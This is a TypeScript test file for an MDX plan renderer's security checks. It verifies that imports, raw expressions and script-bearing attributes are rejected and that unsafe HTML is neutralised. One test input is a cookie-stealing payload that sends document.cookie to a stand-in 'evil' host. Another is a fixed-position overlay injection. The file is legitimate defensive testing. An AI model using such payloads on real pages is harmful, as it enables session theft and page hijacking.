import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vite-plus/test";

import { compilePlanMdx } from "./MdxPlanRenderer";
import { PLAN_BLOCK_COMPONENTS } from "./registry";

/**
 * Verifies the MDX-plan vertical: (1) the byte-stable attr round-trip that is the
 * wire contract for authored plans, and (2) the 3-layer security model. This is
 * the high-risk surface (a wrong round-trip silently corrupts authored plans), so
 * it earns a test per AGENTS.md.
 */

describe("mdx-plan security model", () => {
  it("rejects imports/exports at compile", async () => {
    await expect(compilePlanMdx('import fs from "node:fs"\n\n# hi')).rejects.toThrow();
  });

  it("rejects raw {expression} bodies at compile", async () => {
    await expect(compilePlanMdx("# hi\n\nvalue: {globalThis.location}")).rejects.toThrow();
  });

  // B1 regression: attribute-value expressions compile to executable JS and are
  // NOT reached by the body-node walk. Each of these must be rejected at compile,
  // or a `.mdx` opened in the preview panel runs arbitrary browser JS.
  it.each([
    ["fetch call", "<Code language=\"ts\" code={fetch('https://evil/' + document.cookie)} />"],
  ])("rejects non-literal attribute expression: %s", async (_label, source) => {
    await expect(compilePlanMdx(source)).rejects.toThrow();
  });

  // vocabulary v2: raw lowercase HTML was a styling/overlay escape hatch; only an
  // unstyled inline allow-list renders, with every attribute stripped.
  it("renders a disallowed HTML tag as an error card and strips allowed tags' attributes", async () => {
    const Content = await compilePlanMdx(
      '<div style="position:fixed;inset:0">overlay</div>\n\nPress <kbd class="evil" style="color:red">Esc</kbd> now, <Badge tone="risk">lost</Badge>.',
    );
    const html = renderToStaticMarkup(
      createElement(Content, { components: PLAN_BLOCK_COMPONENTS }),
    );
    expect(html).toContain('data-plan-block-error="div"');
    expect(html).toContain("Raw HTML &lt;div&gt;");
    expect(html).not.toContain("overlay");
    expect(html).not.toContain("position:fixed");
    expect(html).toContain("<kbd>Esc</kbd>");
    expect(html).toContain('<span class="plan-badge plan-badge--risk">lost</span>');
  });

  // S1 regression: an un-id'd block must NOT emit `data-plan-block-id=""` — the
  // empty attr defeats the `assignBlockIds` fallback and collides every un-id'd
  // block onto the first `[data-plan-block-id=""]` match.
  it("omits data-plan-block-id when the author gives no id", async () => {
    const source = [
      '<Code language="ts" code={"const a = 1"} />',
      "",
      '<Code language="ts" code={"const b = 2"} />',
    ].join("\n");
    const Content = await compilePlanMdx(source);
    const html = renderToStaticMarkup(
      createElement(Content, { components: PLAN_BLOCK_COMPONENTS }),
    );
    expect(html).not.toContain('data-plan-block-id=""');
  });
});
